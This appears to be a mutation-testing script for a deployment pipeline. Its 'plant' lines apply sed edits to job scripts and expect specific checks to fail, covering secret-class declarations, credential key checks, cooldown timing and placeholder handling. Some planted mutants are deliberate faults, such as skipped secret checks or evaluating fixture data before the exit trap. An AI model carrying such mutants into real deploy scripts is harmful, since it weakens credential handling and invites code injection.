plant pc1202-s2-job.sh 's/live build id before this box/live build before this box/' "the live id before the first deploy is not recorded"
plant pc1202-s2-job.sh 's/FAILED on its first add/failed early/' "a failed first add (tier b) does not stop the job"
plant pc1202-s2-job.sh 's/build-\$TIER-\$slug.tgz/build-$TIER.tgz/g' "one tarball per plugin is not read"
plant pc1202-s2-job.sh 's/pc_deploy_row.py/pc_deploy_rowx.py/' "a failed deploy has no row"
plant pc1202-s2-untrusted.sh 's/--exclude=build\/cache //' "deref_links does not run before the tarball"
plant pc1202-s2-job.sh 's/fetch_absent_ok "\$O/fetch_absent_okk "$O/' "the deploy log is not checked with fetch_absent_ok"
plant pc1202-s2-job.sh 's/forbidden_ok "\$O/forbidden_okk "$O/' "check_bindings does not use forbidden_ok"
plant pc1202-s2-job.sh 's/bindings_read_ok "\$B" ||/bindings_read_ok "$B"; :/' "does not prove the bindings reply is real"
plant pc1202-s2-job.sh 's/http_allow_read "\$B" >/http_allow_readd "$B" >/' "not read with http_allow_read"
plant pc1202-s2-job.sh 's/mail_from_absent "\$B" ||/mail_from_absent "$B"; :/' "MAIL_FROM is not checked with mail_from_absent"
plant pc1202-s2-job.sh '$a\
# there is no mail binding here' "job claims no mail binding"
plant pc1202-s2-untrusted.sh 's/ | LC_ALL=C sort -z)/)/' "deref_links does not take the links in a fixed order"
# RULING BRICK (#1649): each brick rule goes red on a planted edit
plant pc1202-s2-job.sh 's/exit 4; fi$/: ; fi/' "brick: exit 4 on tier a does not stop the tier"
plant pc1202-s2-job.sh 's/ B_ADDED=0; STORE_DONE=0$/ STORE_DONE=0/' "a bricked site would be reused"
plant pc1202-s2-job.sh 's/ADDED=${ADDED% $SITE}; B_ADDED=0; STORE_DONE=0/ADDED=${ADDED% $SITE}; B_ADDED=0/' "a bricked site would be reused"
plant pc1202-s2-job.sh "s/grep -q 'every part is gone'/grep -q 'done'/" "the removal is not read back as every part gone"
plant pc1202-s2-job.sh 's/^    brick_replace_b "$slug" || exit $?$/    : replace/' "does not replace the site"
plant pc1202-s2-job.sh 's/^    brick_mask || /    : brick_mask || /;s/^    brick_replace_b "$slug" || exit $?$/    brick_replace_b "$slug" || exit $?/' "the secrets are not read before the site is removed"
plant pc1202-s2-job.sh 's/ || return 1; \[ -n "\$v" \] || return 1; addval wp-salt/ || return 1; addval wp-salt/' "an empty secret read is not a stop"
# RULING VALS-CLASSES (#1649): each rule of valclass_rules goes red on a planted edit
plant pc1202-s2-job.sh 's/addval r2-key "$AWS_SECRET_ACCESS_KEY"/addval browser-run-token "$AWS_SECRET_ACCESS_KEY"/' "added but no tier declares it"
plant pc1202-s2-job.sh 's/addval cf-log-token "${PC_LOG_TOKEN:-}"; //' "the class cf-log-token is declared but nothing adds"
plant pc1202-s2-job.sh '/^CLASSES_[AB]=/s/ r2-key//' "a value of the class r2-key is added but no tier declares it"
plant pc1202-s2-job.sh '/^CLASSES_A=/s/r2-key/x-key/' "is not a pc_lib.CANARY_CLASSES class"
plant pc1202-s2-job.sh '$a\
echo x >> "$RT/vals.extra"' "vals.extra is written outside addval"
plant pc1202-s2-job.sh 's/addval operator-token/addval "$cls"/' "not a literal word"
plant pc1202-s2-job.sh '/^CLASSES_B=/s/=.*/=""/' "must be literal, non-empty lists"
plant pc1202-s2-job.sh 's/ PC_VALUE_CLASSES="${CLASSES\/\/ \/,}"//' "the harness is not given the class list"
plant pc1202-s2-job.sh 's/^CLASSES_A="\([^"]*\)"/CLASSES_A="$(echo \1)"/' "a class list is computed"
plant pc1202-s2-job.sh 's/^MASK_ONLY="/MASK_ONLY="vultr-key /' "is MASK_ONLY but is a harness class"
plant pc1202-s2-job.sh 's/^CLASSES=$CLASSES_B; /CLASSES=$CLASSES_B; CLASSES=$CLASSES_B; /' "the tier does not pick its fixed list"
# #1696 M1 to M4 and RV11 N11, N12: each new rule goes red on a planted edit
plant pc1202-s2-job.sh '$a\
: > "$RT/vals.extra"' "not the pinned set"
plant pc1202-s2-job.sh '$a\
python3 -I -c '"'"'open(__import__("sys").argv[1], "w").close()'"'"' "$RT/vals.extra"' "not the pinned set"
plant pc1202-s2-job.sh '$a\
echo x | tee -a "$RT/vals.classes"' "not the pinned set"
plant pc1202-s2-job.sh 's/ >> "$RT\/vals.classes" ;; esac$/ ;; esac/' "not the pinned set"
plant pc1202-s2-job.sh 's/^ckmsg=$(creds_keys_ok "$RT\/creds.env" "$TIER") ||/ckmsg=$(true) ||/' "the key names are not checked before creds.env"
plant pc1202-s2-job.sh 's/ printf .STOPPED: %s.n. "$ckmsg" > "$OUT\/STOP.txt";//' "exit 19 does not write its reason to STOP.txt"
plant pc1202-s2-job.sh 's/ PC_ADMIN_PASSWORD_A A_PREP_AT"/ PC_ADMIN_PASSWORD_A A_PREP_AT EXTRA"/' "the fixed key set of the tier is not the ruled one"
plant pc1202-s2-job.sh 's/^\(ckmsg=.*\)$/set +x/;s/^set -a; \. "$RT\/creds.env"; set +a$/set -a; . "$RT\/creds.env"; set +a\
ckmsg=$(creds_keys_ok "$RT\/creds.env" "$TIER") || { log "CHECK: $ckmsg: STOP"; exit 19; }/' "the key names are not checked before creds.env"
plant pc1202-s2-job.sh 's/v=$(tf_out "$1" "$2" 2>\/dev\/null) \&\& \[ -n "$v" \] || return 1; addval/v=$(tf_out "$1" "$2" 2>\/dev\/null) || return 0; addval/' "tfadd does not fail on a failed or empty read"
plant pc1202-s2-job.sh 's/tf_final() { tf_secrets "$1" || \[ "$1" != "$SITE" \]; }/tf_final() { tf_secrets "$1" || true; }/' "tf_final does not stop on the owned site"
plant pc1202-s2-job.sh 's/for s in $SITE_A $ADDED; do tf_final "$s" ||/for s in $SITE_A $ADDED; do tf_final "$s" || true ||/' "finalize does not stop when the terraform secrets"
plant pc1202-s2-job.sh 's/\[ "$STORE_DONE" = 1 \] || { tf_secrets "$SITE" || {/[ "$STORE_DONE" = 1 ] || { : || {/' "the five secrets are not read after the first good deploy"
plant pc1202-s2-job.sh 's/echo "limit (#1696 M4)/echo "note (#1696 M4)/' "the temporary R2 credential limit is not stated"
plant pc1202-s2-job.sh 's/ BUILD_ID=$(staged_id "$slug") || exit 72; export BUILD_ID//;s/^    BUILD_ID=$(staged_id "$slug") || exit 72; export BUILD_ID .*$/    :/' "BUILD=0 is not given the staged build id"
plant pc1202-s2-job.sh 's/cool=${2:-75} rm_done/cool=${2:-10} rm_done/' "the wait is not 75 s by default"
plant pc1202-s2-job.sh 's/cool=${2:-75} rm_done/cool=${2:-75}/' "the wait is not 75 s by default, or rm_done is not local"
plant pc1202-s2-job.sh 's/cool=${2:-75}/cool=${RB_COOLDOWN:-75}/;s/^  \(rm_done=$(date +%s); while\)/  : RB_COOLDOWN \1/' "an environment knob for the wait"
plant pc1202-s2-job.sh 's/^\(  grep -q .every part is gone. "$l" .*\)$/  rm_done=$(date +%s); while [ $(( $(date +%s) - rm_done )) -lt "$cool" ]; do sleep 1; done\
\1/' "the wait does not start after the removal"
# #1855: runtime data may only be evaluated after finalize owns the exit.
plant pc1202-s2-job.sh '/^trap finalize EXIT$/i\
eval "$fixture"' "data-evaluating command before finalize"
plant pc1202-s2-job.sh '/^trap finalize EXIT$/i\
. "$fixture/env"' "data-evaluating command before finalize"
# #1820
plant pc1202-s2-job.sh 's/export KIND=a PLACEMENT="$A_PLACEMENT"/export KIND=a PLACEMENT=azure:westus2/' "names azure or wpref"
plant pc1202-s2-job.sh '$a\
# the wpref database' "names azure or wpref"
plant pc1202-s2-a-prep.sh '$a\
# Azure firewall rule' "names azure or wpref"
plant pc1202-s2-job.sh 's/export KIND=a PLACEMENT="$A_PLACEMENT"/export KIND=a PLACEMENT=aws:us-east-1/' "not the input A_PLACEMENT"
plant pc1202-s2-prep.sh 's/^A_OCV=__A_OCV__/A_OCV=0/' "placeholders: A_PLACEMENT, A_HOST_LABEL and A_OCV"
plant pc1202-s2-prep.sh 's/^A_PLACEMENT=__A_PLACEMENT__/A_PLACEMENT=aws:us-east-1/' "placeholders: A_PLACEMENT, A_HOST_LABEL and A_OCV"
echo "$fails failing check(s)"
exit $((fails > 0))
